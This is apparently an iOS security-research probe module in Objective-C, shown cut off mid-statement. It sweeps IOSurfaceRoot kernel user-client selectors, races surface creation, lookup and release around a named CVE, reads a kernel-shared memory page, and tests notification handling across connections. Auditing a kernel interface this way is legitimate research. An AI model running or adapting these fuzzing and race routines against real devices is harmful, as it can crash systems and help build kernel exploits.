#import "KPIOSurfaceIOFBProbeModule.h"
#import "KPLog.h"
#import "KPSoftSymbols.h"
#import <UIKit/UIKit.h>
#import <CoreGraphics/CoreGraphics.h>
#import <IOSurface/IOSurfaceRef.h>
#if __has_include(<ptrauth.h>)
#include <ptrauth.h>
#endif
#import <dlfcn.h>
#import <mach/mach.h>
#import <pthread.h>
#import <sched.h>
#import <stdatomic.h>
#import <unistd.h>

@interface KPIOSurfaceIOFBProbeModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPIOSurfaceIOFBProbeModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"v5.iosurface.iofb";
        _title = @"IOSurface & IOKit Open Surface";
        _subtitle = @"27.2 kext diff: IOSurface lock/useCount/port & open UserClient ucType audit";
        _icon = @"rectangle.3.group";
        _section = KPTestSectionKernelProbes;
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV5 · IOSurface & IOKit Open Surface ===\n"];
    [report appendFormat:@"iOS %@ uid=%d\n", UIDevice.currentDevice.systemVersion, getuid()];

    [report appendString:@"\n--- Phase 1: IOSurface Allocation, Lock, UseCount & Mach Port ---\n"];
    NSDictionary *props = @{
        (__bridge NSString *)kIOSurfaceWidth: @64,
        (__bridge NSString *)kIOSurfaceHeight: @64,
        (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
    };
    IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (surface) {
        uint32_t sid = IOSurfaceGetID(surface);
        size_t allocSize = IOSurfaceGetAllocSize(surface);
        uint32_t seedBefore = IOSurfaceGetSeed(surface);
        uint32_t seedRO = 0, seedRW = 0;
        kern_return_t lkRO = IOSurfaceLock(surface, kIOSurfaceLockReadOnly, &seedRO);
        void *base = IOSurfaceGetBaseAddress(surface);
        kern_return_t ulkRO = IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, &seedRO);

        kern_return_t lkRW = IOSurfaceLock(surface, 0, &seedRW);
        kern_return_t ulkRW = IOSurfaceUnlock(surface, 0, &seedRW);
        uint32_t seedAfter = IOSurfaceGetSeed(surface);

        int32_t uc0 = IOSurfaceGetUseCount(surface);
        IOSurfaceIncrementUseCount(surface);
        int32_t uc1 = IOSurfaceGetUseCount(surface);
        Boolean inUse = IOSurfaceIsInUse(surface);
        IOSurfaceDecrementUseCount(surface);
        int32_t uc2 = IOSurfaceGetUseCount(surface);

        IOSurfaceRef looked = IOSurfaceLookup(sid);
        uint32_t lookedId = looked ? IOSurfaceGetID(looked) : 0;
        if (looked) CFRelease(looked);

        mach_port_t surfPort = IOSurfaceCreateMachPort(surface);
        IOSurfaceRef fromPort = (surfPort != MACH_PORT_NULL) ? IOSurfaceLookupFromMachPort(surfPort) : NULL;
        uint32_t portSid = fromPort ? IOSurfaceGetID(fromPort) : 0;
        if (fromPort) CFRelease(fromPort);
        if (surfPort != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), surfPort);

        uint32_t oldPurge = 0;
        kern_return_t pkr = IOSurfaceSetPurgeable(surface, kIOSurfacePurgeableKeepCurrent, &oldPurge);

        [report appendFormat:@"  IOSurfaceCreate OK id=%u allocSize=%zu base=%p\n", sid, allocSize, base];
        [report appendFormat:@"  lockRO=0x%x unlockRO=0x%x lockRW=0x%x unlockRW=0x%x seed=%u->%u\n",
         lkRO, ulkRO, lkRW, ulkRW, seedBefore, seedAfter];
        [report appendFormat:@"  useCount=%d->%d->%d isInUse=%d lookupId=%u machPort=0x%x portSid=%u purgeKr=0x%x(state=%u)\n",
         uc0, uc1, uc2, (int)inUse, lookedId, surfPort, portSid, pkr, oldPurge];

        [report appendString:@"\n--- Phase 1B: IOSurface Lock & Concurrency Semantics (CVE-2026-112477) ---\n"];
        uint32_t nestSeed1 = 0, nestSeed2 = 0;
        kern_return_t n1 = IOSurfaceLock(surface, kIOSurfaceLockReadOnly, &nestSeed1);
        kern_return_t n2 = IOSurfaceLock(surface, 0, &nestSeed2);
        uint32_t lockPurgeState = 0;
        kern_return_t pLocked = IOSurfaceSetPurgeable(surface, kIOSurfacePurgeableKeepCurrent, &lockPurgeState);
        if (n2 == KERN_SUCCESS) IOSurfaceUnlock(surface, 0, &nestSeed2);
        if (n1 == KERN_SUCCESS) IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, &nestSeed1);

        IOSurfaceRef alias = IOSurfaceLookup(sid);
        kern_return_t aLock1 = IOSurfaceLock(surface, 0, &nestSeed1);
        kern_return_t aLock2 = alias ? IOSurfaceLock(alias, kIOSurfaceLockReadOnly, &nestSeed2) : KERN_INVALID_ARGUMENT;
        uint32_t volOld = 0, nvOld = 0;
        kern_return_t pVolLocked = IOSurfaceSetPurgeable(surface, kIOSurfacePurgeableVolatile, &volOld);
        kern_return_t pNvLocked = IOSurfaceSetPurgeable(surface, kIOSurfacePurgeableNonVolatile, &nvOld);
        if (aLock2 == KERN_SUCCESS && alias) IOSurfaceUnlock(alias, kIOSurfaceLockReadOnly, &nestSeed2);
        if (aLock1 == KERN_SUCCESS) IOSurfaceUnlock(surface, 0, &nestSeed1);
        if (alias) CFRelease(alias);

        mach_port_t mp2 = IOSurfaceCreateMachPort(surface);
        IOSurfaceRef mpAlias = (mp2 != MACH_PORT_NULL) ? IOSurfaceLookupFromMachPort(mp2) : NULL;
        kern_return_t mpLock1 = IOSurfaceLock(surface, 0, &nestSeed1);
        kern_return_t mpLock2 = mpAlias ? IOSurfaceLock(mpAlias, 0, &nestSeed2) : KERN_INVALID_ARGUMENT;
        if (mpLock2 == KERN_SUCCESS && mpAlias) IOSurfaceUnlock(mpAlias, 0, &nestSeed2);
        if (mpLock1 == KERN_SUCCESS) IOSurfaceUnlock(surface, 0, &nestSeed1);
        if (mpAlias) CFRelease(mpAlias);
        if (mp2 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), mp2);

        __block int32_t lockErrs = 0;
        __block int32_t unlockErrs = 0;
        uint32_t seedPreRace = IOSurfaceGetSeed(surface);
        int32_t ucPreRace = IOSurfaceGetUseCount(surface);
        dispatch_group_t grp = dispatch_group_create();
        dispatch_queue_t q = dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0);
        for (int worker = 0; worker < 2; worker++) {
            dispatch_group_async(grp, q, ^{
                for (int iter = 0; iter < 200; iter++) {
                    uint32_t s = 0;
                    kern_return_t lkr = IOSurfaceLock(surface, kIOSurfaceLockReadOnly, &s);
                    if (lkr != KERN_SUCCESS) {
                        __sync_fetch_and_add(&lockErrs, 1);
                    } else {
                        kern_return_t ukr = IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, &s);
                        if (ukr != KERN_SUCCESS) __sync_fetch_and_add(&unlockErrs, 1);
                    }
                    IOSurfaceIncrementUseCount(surface);
                    IOSurfaceDecrementUseCount(surface);
                }
            });
        }
        dispatch_group_wait(grp, DISPATCH_TIME_FOREVER);
        uint32_t seedPostRace = IOSurfaceGetSeed(surface);
        int32_t ucPostRace = IOSurfaceGetUseCount(surface);

        [report appendFormat:@"  nested(RO->RW): ro=0x%x rw=0x%x purgeWhileLocked=0x%x\n", n1, n2, pLocked];
        [report appendFormat:@"  crossHandle(RW->lookupRO): rw=0x%x aliasRo=0x%x purgeVol=0x%x(old=%u) purgeNv=0x%x(old=%u)\n",
         aLock1, aLock2, pVolLocked, volOld, pNvLocked, nvOld];
        [report appendFormat:@"  machPortAlias(RW->RW): rw1=0x%x rw2=0x%x\n", mpLock1, mpLock2];
        [report appendFormat:@"  concurrent2x200: lockErr=%d unlockErr=%d seed=%u->%u useCount=%d->%d\n",
         lockErrs, unlockErrs, seedPreRace, seedPostRace, ucPreRace, ucPostRace];

        // Phase 1B.2: Purgeable Empty + alias lock/base behavior
        uint32_t emptyOld = 0;
        kern_return_t pEmpty = IOSurfaceSetPurgeable(surface, kIOSurfacePurgeableEmpty, &emptyOld);
        IOSurfaceRef aliasEmpty = IOSurfaceLookup(sid);
        uint32_t emptySeed = 0;
        kern_return_t lkEmpty = aliasEmpty ? IOSurfaceLock(aliasEmpty, kIOSurfaceLockReadOnly, &emptySeed) : KERN_INVALID_ARGUMENT;
        void *emptyBase = aliasEmpty ? IOSurfaceGetBaseAddress(aliasEmpty) : NULL;
        if (lkEmpty == KERN_SUCCESS && aliasEmpty) IOSurfaceUnlock(aliasEmpty, kIOSurfaceLockReadOnly, &emptySeed);
        if (aliasEmpty) CFRelease(aliasEmpty);
        uint32_t restoreOld = 0;
        kern_return_t pRestore = IOSurfaceSetPurgeable(surface, kIOSurfacePurgeableNonVolatile, &restoreOld);
        IOSurfaceSetValue(surface, CFSTR("kp_probe_key"), CFSTR("kp_val"));
        CFTypeRef gotVal = IOSurfaceCopyValue(surface, CFSTR("kp_probe_key"));
        BOOL propMatch = (gotVal && CFEqual(gotVal, CFSTR("kp_val")));
        if (gotVal) CFRelease(gotVal);
        IOSurfaceRemoveValue(surface, CFSTR("kp_probe_key"));
        [report appendFormat:@"  purgeEmpty(old=%u): kr=0x%x aliasLock=0x%x base=%p restore=0x%x(old=%u) propRT=%@\n",
         emptyOld, pEmpty, lkEmpty, emptyBase, pRestore, restoreOld, propMatch ? @"YES" : @"NO"];

        CFRelease(surface);
    } else {
        [report appendString:@"  IOSurfaceCreate FAILED\n"];
    }

    const KPIOKitAPI *io = KPGetIOKitAPI();
    if (io->ready && io->callMethod) {
        CFMutableDictionaryRef srMatch = io->matching("IOSurfaceRoot");
        kp_io_service_t srSvc = srMatch ? io->getMatchingService(0, srMatch) : 0;
        kp_io_connect_t srConn = 0;
        if (srSvc && io->serviceOpen(srSvc, mach_task_self(), 0, &srConn) == KERN_SUCCESS && srConn) {
            uint64_t vBefore = 0, vDuring = 0, vAfter = 0;
            uint32_t cnt = 1;
            kern_return_t k1 = io->callMethod(srConn, 32, NULL, 0, NULL, 0, &vBefore, &cnt, NULL, NULL);
            IOSurfaceRef tmpSurf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
            cnt = 1;
            kern_return_t k2 = io->callMethod(srConn, 32, NULL, 0, NULL, 0, &vDuring, &cnt, NULL, NULL);
            if (tmpSurf) CFRelease(tmpSurf);
            cnt = 1;
            kern_return_t k3 = io->callMethod(srConn, 32, NULL, 0, NULL, 0, &vAfter, &cnt, NULL, NULL);
            [report appendFormat:@"  IOSurfaceRoot sel[32]: pre=0x%llx(0x%x) withSurf=0x%llx(0x%x) post=0x%llx(0x%x)\n",
             vBefore, k1, vDuring, k2, vAfter, k3];
            if (k1 == KERN_SUCCESS && vBefore != 0) {
                vm_address_t qAddr = (vm_address_t)vBefore;
                vm_size_t qSz = 0;
                vm_region_extended_info_data_t qInfo = {0};
                mach_msg_type_number_t qCnt = VM_REGION_EXTENDED_INFO_COUNT;
                mach_port_t qObj = MACH_PORT_NULL;
                kern_return_t qkr = vm_region_64(mach_task_self(), &qAddr, &qSz, VM_REGION_EXTENDED_INFO,
                                                 (vm_region_info_t)&qInfo, &qCnt, &qObj);
                if (qObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qObj);
                uint64_t words[2] = {0, 0};
                vm_size_t readOut = 0;
                kern_return_t rkr = vm_read_overwrite(mach_task_self(), (vm_address_t)vBefore, sizeof(words),
                                                      (vm_address_t)words, &readOut);
                [report appendFormat:@"  sel[32] vm_region: kr=0x%x base=0x%lx sz=0x%lx prot=0x%x/%u sm=%u | read=0x%x [0x%llx,0x%llx]\n",
                 qkr, (unsigned long)qAddr, (unsigned long)qSz, (unsigned)qInfo.protection,
                 (unsigned)qInfo.external_pager, (unsigned)qInfo.share_mode, rkr, words[0], words[1]];

                // Scan full 16KB shared page while a locked IOSurface is active
                IOSurfaceRef scanSurf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                uint32_t scanSid = scanSurf ? IOSurfaceGetID(scanSurf) : 0;
                uint32_t scanSeed = 0;
                if (scanSurf) {
                    IOSurfaceLock(scanSurf, 0, &scanSeed);
                    IOSurfaceIncrementUseCount(scanSurf);
                }
                const uint64_t *slotPtr = (const uint64_t *)(uintptr_t)vBefore;
                NSUInteger slotCount = (qSz >= 16384 && qSz <= 65536) ? (qSz / sizeof(uint64_t)) : 2048;
                NSUInteger nonZero = 0;
                NSMutableArray<NSString *> *nzHits = [NSMutableArray array];
                for (NSUInteger si = 0; si < slotCount; si++) {
                    uint64_t val = slotPtr[si];
                    if (val != 0) {
                        nonZero++;
                        if (nzHits.count < 8) {
                            [nzHits addObject:[NSString stringWithFormat:@"%lu=0x%llx", (unsigned long)si, val]];
                        }
                    }
                }
                uint64_t sidSlotVal = (scanSid < slotCount) ? slotPtr[scanSid] : 0;
                if (scanSurf) {
                    IOSurfaceDecrementUseCount(scanSurf);
                    IOSurfaceUnlock(scanSurf, 0, &scanSeed);
                    CFRelease(scanSurf);
                }
                [report appendFormat:@"  sel[32] scan(%lu qwords): nonZero=%lu sid(%u)Slot=0x%llx hits=[%@]\n",
                 (unsigned long)slotCount, (unsigned long)nonZero, scanSid, sidSlotVal,
                 [nzHits componentsJoinedByString:@","]];
            }

            // Phase 1B.3: Concurrent surface registry lookup/create/release timing (CVE-2026-112477)
            {
                kp_io_connect_t regConnB = 0;
                kern_return_t openB = io->serviceOpen(srSvc, mach_task_self(), 0, &regConnB);
                if (openB == KERN_SUCCESS && regConnB) {
                    __block int32_t regLuOk = 0, regLuFail = 0, regSel4Ok = 0, regSel4Err = 0, regLockOk = 0;
                    dispatch_queue_t regQ = dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_HIGH, 0);
                    for (int rr = 0; rr < 24; rr++) {
                        IOSurfaceRef rSurf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                        if (!rSurf) continue;
                        uint32_t rSid = IOSurfaceGetID(rSurf);
                        dispatch_group_t rGrp = dispatch_group_create();
                        dispatch_group_async(rGrp, regQ, ^{
                            usleep((useconds_t)(rr % 4));
                            IOSurfaceRef looked = IOSurfaceLookup(rSid);
                            if (looked) {
                                uint32_t lSeed = 0;
                                if (IOSurfaceLock(looked, kIOSurfaceLockReadOnly, &lSeed) == KERN_SUCCESS) {
                                    __sync_fetch_and_add(&regLockOk, 1);
                                    IOSurfaceUnlock(looked, kIOSurfaceLockReadOnly, &lSeed);
                                }
                                CFRelease(looked);
                                __sync_fetch_and_add(&regLuOk, 1);
                            } else {
                                __sync_fetch_and_add(&regLuFail, 1);
                            }
                        });
                        dispatch_group_async(rGrp, regQ, ^{
                            usleep((useconds_t)((rr + 1) % 3));
                            uint64_t luIn = (uint64_t)rSid;
                            uint8_t *luOutB = (uint8_t *)calloc(1, 0xc68);
                            if (luOutB) {
                                size_t luOutSz = 0xc68;
                                kern_return_t l4 = io->callMethod(regConnB, 4, &luIn, 1, NULL, 0, NULL, NULL, luOutB, &luOutSz);
                                if (l4 == KERN_SUCCESS) __sync_fetch_and_add(&regSel4Ok, 1);
                                else __sync_fetch_and_add(&regSel4Err, 1);
                                free(luOutB);
                            }
                        });
                        usleep((useconds_t)(rr % 5));
                        CFRelease(rSurf);
                        dispatch_group_wait(rGrp, DISPATCH_TIME_FOREVER);
                    }
                    io->serviceClose(regConnB);
                    [report appendFormat:@"  IOSurfaceRoot registryRace24(112477): lu=(%d/%d) lockOk=%d sel4=(%d/%d)\n",
                     regLuOk, regLuFail, regLockOk, regSel4Ok, regSel4Err];
                }
            }

            // Probe IOSurfaceRoot 1-scalar & 2-scalar signatures across exact output shapes using real surfaceID
            // (excluding release sel[1], guarded by 2500ms watchdog)
            IOSurfaceRef probeSurf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
            uint32_t realSid = probeSurf ? IOSurfaceGetID(probeSurf) : 0x7FFFFFFFU;
            NSMutableArray<NSString *> *s1Hits = [NSMutableArray array];
            NSMutableArray<NSString *> *s2Hits = [NSMutableArray array];
            NSMutableArray<NSString *> *stHits = [NSMutableArray array];
            __block volatile int32_t lastSrSel = -1;
            dispatch_semaphore_t srSem = dispatch_semaphore_create(0);
            dispatch_queue_t srQ = dispatch_queue_create("com.stealth.kexproofv5.sr.sweep", DISPATCH_QUEUE_SERIAL);
            dispatch_async(srQ, ^{
                uint8_t inSt64[64] = {0};
                memcpy(inSt64, &realSid, sizeof(realSid));
                struct { uint32_t sc; size_t st; } outShapes[] = {
                    { 0, 0 }, { 1, 0 }, { 2, 0 }, { 0, 4 }, { 0, 8 }, { 0, 16 }, { 0, 64 }, { 0, 256 },
                    { 0, 512 }, { 0, 1024 }, { 0, 3544 }, { 0, 3552 }, { 0, 4096 }
                };
                uint8_t bigStBuf[4096] = {0};
                for (uint32_t sel = 0; sel <= 47; sel++) {
                    if (sel == 1) continue; // skip release_surface selector on active handle
                    lastSrSel = (int32_t)sel;
                    uint64_t in1 = (uint64_t)realSid;
                    uint64_t in2[2] = { (uint64_t)realSid, 0 };
                    uint64_t outBuf[4] = {0};
                    for (size_t oi = 0; oi < sizeof(outShapes) / sizeof(outShapes[0]); oi++) {
                        uint32_t outCnt = outShapes[oi].sc;
                        size_t stCnt = outShapes[oi].st;
                        kern_return_t r1 = io->callMethod(srConn, sel, &in1, 1, NULL, 0,
                                                          outCnt ? outBuf : NULL, outCnt ? &outCnt : NULL,
                                                          stCnt ? bigStBuf : NULL, stCnt ? &stCnt : NULL);
                        if (r1 != (kern_return_t)0xe00002c2 && r1 != (kern_return_t)0xe00002c7) {
                            [s1Hits addObject:[NSString stringWithFormat:@"%u=0x%x(sc=%u,st=%zu)", sel, r1, outCnt, stCnt]];
                            break;
                        }
                    }
                    for (size_t oi = 0; oi < sizeof(outShapes) / sizeof(outShapes[0]); oi++) {
                        uint32_t outCnt = outShapes[oi].sc;
                        size_t stCnt = outShapes[oi].st;
                        kern_return_t r2 = io->callMethod(srConn, sel, in2, 2, NULL, 0,
                                                          outCnt ? outBuf : NULL, outCnt ? &outCnt : NULL,
                                                          stCnt ? bigStBuf : NULL, stCnt ? &stCnt : NULL);
                        if (r2 != (kern_return_t)0xe00002c2 && r2 != (kern_return_t)0xe00002c7) {
                            [s2Hits addObject:[NSString stringWithFormat:@"%u=0x%x(sc=%u,st=%zu)", sel, r2, outCnt, stCnt]];
                            break;
                        }
                    }
                    for (size_t oi = 0; oi < sizeof(outShapes) / sizeof(outShapes[0]); oi++) {
                        uint32_t outCnt = outShapes[oi].sc;
                        size_t stCnt = outShapes[oi].st;
                        kern_return_t rs = io->callMethod(srConn, sel, NULL, 0, inSt64, sizeof(inSt64),
                                                          outCnt ? outBuf : NULL, outCnt ? &outCnt : NULL,
                                                          stCnt ? bigStBuf : NULL, stCnt ? &stCnt : NULL);
                        if (rs != (kern_return_t)0xe00002c2 && rs != (kern_return_t)0xe00002c7) {
                            [stHits addObject:[NSString stringWithFormat:@"%u=0x%x(sc=%u,st=%zu)", sel, rs, outCnt, stCnt]];
                            break;
                        }
                    }
                }
                dispatch_semaphore_signal(srSem);
            });
            BOOL srTimedOut = (dispatch_semaphore_wait(srSem, dispatch_time(DISPATCH_TIME_NOW, 2500 * NSEC_PER_MSEC)) != 0);
            [report appendFormat:@"  IOSurfaceRoot(sid=%u%s) 1-sc=[%@] 2-sc=[%@] st64=[%@]\n",
             realSid, srTimedOut ? " TIMEOUT" : "",
             [s1Hits componentsJoinedByString:@","],
             [s2Hits componentsJoinedByString:@","],
             [stHits componentsJoinedByString:@","]];
            if (srTimedOut) {
                [report appendFormat:@"  IOSurfaceRoot sweep timed out at sel=%d\n", (int)lastSrSel];
            } else {
                // Connected check: test sel[19] (st64), sel[36] (outSc=2), sel[38] (outSc=4), sel[41] (1sc), sel[30] (1sc->1sc) and conn2 sel[32]
                uint8_t st19[64] = {0};
                memcpy(st19, &realSid, sizeof(realSid));
                kern_return_t k19 = io->callMethod(srConn, 19, NULL, 0, st19, sizeof(st19), NULL, NULL, NULL, NULL);
                uint64_t in36 = (uint64_t)realSid;
                uint64_t out36[2] = {0, 0};
                uint32_t cnt36 = 2;
                kern_return_t k36 = io->callMethod(srConn, 36, &in36, 1, NULL, 0, out36, &cnt36, NULL, NULL);
                uint64_t out38[4] = {0};
                uint32_t cnt38 = 4;
                kern_return_t k38 = io->callMethod(srConn, 38, &in36, 1, NULL, 0, out38, &cnt38, NULL, NULL);
                kern_return_t k41 = io->callMethod(srConn, 41, &in36, 1, NULL, 0, NULL, NULL, NULL, NULL);
                uint64_t out30 = 0;
                uint32_t cnt30 = 1;
                kern_return_t k30 = io->callMethod(srConn, 30, &in36, 1, NULL, 0, &out30, &cnt30, NULL, NULL);

                kp_io_connect_t srConn2 = 0;
                uint64_t vConn2 = 0;
                kern_return_t k32b = KERN_FAILURE;
                if (io->serviceOpen(srSvc, mach_task_self(), 0, &srConn2) == KERN_SUCCESS && srConn2) {
                    uint32_t c32 = 1;
                    k32b = io->callMethod(srConn2, 32, NULL, 0, NULL, 0, &vConn2, &c32, NULL, NULL);
                    io->serviceClose(srConn2);
                }
                [report appendFormat:@"  IOSurfaceRoot connected: sel19(sid=%u)=0x%x sel36=0x%x[0x%llx,0x%llx] sel38=0x%x[0x%llx,0x%llx,0x%llx,0x%llx] sel41=0x%x sel30=0x%x(0x%llx) conn2_sel32=0x%llx(0x%x)\n",
                 realSid, k19, k36, out36[0], out36[1], k38, out38[0], out38[1], out38[2], out38[3], k41, k30, out30, vConn2, k32b];

                // Phase 1C: IOSurfaceRoot Async Notification Lifecycle (27.0.1 vs 27.2 func 799/800/801/883/945 +0xf1)
                if (io->callAsyncMethod || io->callAsyncStructMethod) {
                    // Bind probeSurf (realSid) onto srConn via sel=4 (lookup_surface, out=0xc68) so func 801 matches uc handle table
                    uint64_t luIn = (uint64_t)realSid;
                    uint8_t *luOut = (uint8_t *)calloc(1, 0xc68);
                    size_t luOutSz = 0xc68;
                    kern_return_t luKr = luOut ? io->callMethod(srConn, 4, &luIn, 1, NULL, 0, NULL, NULL, luOut, &luOutSz) : (kern_return_t)0xe00002bd;

                    mach_port_t wakePort = MACH_PORT_NULL;
                    kern_return_t wpAlloc = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wakePort);
                    kern_return_t wpRight = (wpAlloc == KERN_SUCCESS) ?
                        mach_port_insert_right(mach_task_self(), wakePort, wakePort, MACH_MSG_TYPE_MAKE_SEND) : wpAlloc;
                    if (wpAlloc == KERN_SUCCESS && wpRight == KERN_SUCCESS && wakePort != MACH_PORT_NULL) {
                        uint64_t nRef[2] = { 0x4b50353430000001ULL, 0x4b50524546000001ULL };
                        uint64_t nIn[3] = { 0x1122334455667788ULL, (uint64_t)realSid, 0x99aabbccddeeff00ULL };
                        kern_return_t nullWakeKr = io->callMethod(srConn, 17, NULL, 0, nIn, sizeof(nIn), NULL, NULL, NULL, NULL);
                        kern_return_t addKr = io->callAsyncStructMethod ?
                            io->callAsyncStructMethod(srConn, 17, wakePort, nRef, 2, nIn, sizeof(nIn), NULL, NULL) :
                            io->callAsyncMethod(srConn, 17, wakePort, nRef, 2, NULL, 0, nIn, sizeof(nIn), NULL, NULL, NULL, NULL);
                        kern_return_t dupKr = io->callAsyncStructMethod ?
                            io->callAsyncStructMethod(srConn, 17, wakePort, nRef, 2, nIn, sizeof(nIn), NULL, NULL) :
                            io->callAsyncMethod(srConn, 17, wakePort, nRef, 2, NULL, 0, nIn, sizeof(nIn), NULL, NULL, NULL, NULL);

                        // Drive surface useCount 1->0 and purgeable transition to trigger func 801 -> notify_send
                        IOSurfaceIncrementUseCount(probeSurf);
                        IOSurfaceDecrementUseCount(probeSurf);
                        uint64_t ucSc[2] = { (uint64_t)realSid, 0 };
                        io->callMethod(srConn, 14, ucSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                        io->callMethod(srConn, 15, ucSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                        uint32_t oldP = 0;
                        IOSurfaceSetPurgeable(probeSurf, kIOSurfacePurgeableVolatile, &oldP);
                        IOSurfaceSetPurgeable(probeSurf, kIOSurfacePurgeableNonVolatile, &oldP);

                        typedef struct {
                            mach_msg_header_t hdr;
                            uint8_t body[256];
                        } KPWakeRxMsg;
                        KPWakeRxMsg rxMsg;
                        int rxCount = 0;
                        mach_msg_id_t firstMsgId = 0;
                        mach_msg_size_t firstMsgSz = 0;
                        uint64_t rxQ[6] = {0};
                        kern_return_t firstRxKr = KERN_OPERATION_TIMED_OUT;
                        for (int ri = 0; ri < 4; ri++) {
                            memset(&rxMsg, 0, sizeof(rxMsg));
                            kern_return_t rkr = mach_msg(&rxMsg.hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT,
                                                         0, sizeof(rxMsg), wakePort, 30, MACH_PORT_NULL);
                            if (ri == 0) firstRxKr = rkr;
                            if (rkr == KERN_SUCCESS) {
                                if (rxCount == 0) {
                                    firstMsgId = rxMsg.hdr.msgh_id;
                                    firstMsgSz = rxMsg.hdr.msgh_size;
                                    memcpy(rxQ, rxMsg.body, sizeof(rxQ));
                                }
                                rxCount++;
                            } else {
                                break;
                            }
                        }

                        kern_return_t remKr = io->callMethod(srConn, 18, NULL, 0, nIn, sizeof(nIn), NULL, NULL, NULL, NULL);
                        kern_return_t rem2Kr = io->callMethod(srConn, 18, NULL, 0, nIn, sizeof(nIn), NULL, NULL, NULL, NULL);

                        // Also re-check sel[32], sel[38], sel[41], sel[30], sel[36] on srConn itself (where lu4=0x0 bound realSid)
                        // Dispatch table shapes (27.0.1): sel[38]: 1sc->4sc, sel[41]: 1sc->0, sel[30]: 1sc->varStructOut, sel[36]: 1sc->2sc
                        uint32_t luW[4] = {0};
                        if (luOut && luKr == KERN_SUCCESS) memcpy(luW, luOut, sizeof(luW));
                        uint64_t shVaAfterLu = 0; uint32_t shCntAfterLu = 1;
                        kern_return_t kShAfterLu = io->callMethod(srConn, 32, NULL, 0, NULL, 0, &shVaAfterLu, &shCntAfterLu, NULL, NULL);
                        NSUInteger nzConn1 = 0; uint64_t slotConn1 = 0;
                        if (kShAfterLu == KERN_SUCCESS && shVaAfterLu) {
                            const uint64_t *p1 = (const uint64_t *)(uintptr_t)shVaAfterLu;
                            for (NSUInteger si = 0; si < 2048; si++) {
                                if (p1[si] != 0) nzConn1++;
                            }
                            if (realSid < 2048) slotConn1 = p1[realSid];
                        }
                        uint64_t pbSidIn = (uint64_t)realSid;
                        uint64_t pb38Out[4] = {0}; uint32_t pb38OutCnt = 4;
                        kern_return_t pb38Kr = io->callMethod(srConn, 38, &pbSidIn, 1, NULL, 0, pb38Out, &pb38OutCnt, NULL, NULL);
                        kern_return_t pb41Kr = io->callMethod(srConn, 41, &pbSidIn, 1, NULL, 0, NULL, NULL, NULL, NULL);
                        uint8_t *pb30StOut = (uint8_t *)calloc(1, 4096);
                        size_t pb30StSz = pb30StOut ? 4096 : 0;
                        kern_return_t pb30Kr = pb30StOut ? io->callMethod(srConn, 30, &pbSidIn, 1, NULL, 0, NULL, NULL, pb30StOut, &pb30StSz) : (kern_return_t)0xe00002bd;
                        uint64_t pb30W0 = 0;
                        if (pb30StOut && pb30StSz >= 8) memcpy(&pb30W0, pb30StOut, 8);
                        if (pb30StOut) free(pb30StOut);
                        uint64_t pb36Out[2] = {0}; uint32_t pb36OutCnt = 2;
                        kern_return_t pb36Kr = io->callMethod(srConn, 36, &pbSidIn, 1, NULL, 0, pb36Out, &pb36OutCnt, NULL, NULL);

                        // Isolated global notify-list check: register on srConnB, verify sel=18 on srConn cannot remove srConnB's node (old#800 filters node->uc == uc), then clean up on srConnB
                        kp_io_connect_t srConnB = 0;
                        kern_return_t bLuKr = KERN_FAILURE, bAddKr = KERN_FAILURE, bCrossRemKr = KERN_FAILURE, bSelfRemKr = KERN_FAILURE, bCloseKr = KERN_FAILURE, cAddKr = KERN_FAILURE;
                        IOSurfaceRef probeSurfB = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                            (id)kIOSurfaceWidth: @64,
                            (id)kIOSurfaceHeight: @64,
                            (id)kIOSurfaceBytesPerElement: @4,
                            (id)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                        });
                        uint32_t bSid = probeSurfB ? IOSurfaceGetID(probeSurfB) : realSid;
                        if (io->serviceOpen(srSvc, mach_task_self(), 0, &srConnB) == KERN_SUCCESS && srConnB) {
                            if (luOut) {
                                uint64_t bLuIn = (uint64_t)bSid;
                                luOutSz = 0xc68;
                                bLuKr = io->callMethod(srConnB, 4, &bLuIn, 1, NULL, 0, NULL, NULL, luOut, &luOutSz);
                                size_t srBLuSz = 0xc68;
                                io->callMethod(srConn, 4, &bLuIn, 1, NULL, 0, NULL, NULL, luOut, &srBLuSz);
                            }
                            uint64_t bIn[3] = { 0x2233445566778899ULL, (uint64_t)bSid, 0x1ULL };
                            bAddKr = io->callAsyncStructMethod ?
                                io->callAsyncStructMethod(srConnB, 17, wakePort, nRef, 2, bIn, sizeof(bIn), NULL, NULL) :
                                io->callAsyncMethod(srConnB, 17, wakePort, nRef, 2, NULL, 0, bIn, sizeof(bIn), NULL, NULL, NULL, NULL);
                            bCrossRemKr = io->callMethod(srConn, 18, NULL, 0, bIn, sizeof(bIn), NULL, NULL, NULL, NULL);
                            bSelfRemKr = io->callMethod(srConnB, 18, NULL, 0, bIn, sizeof(bIn), NULL, NULL, NULL, NULL);
                            bCloseKr = io->serviceClose(srConnB);
                            cAddKr = io->callAsyncStructMethod ?
                                io->callAsyncStructMethod(srConnB, 17, wakePort, nRef, 2, bIn, sizeof(bIn), NULL, NULL) :
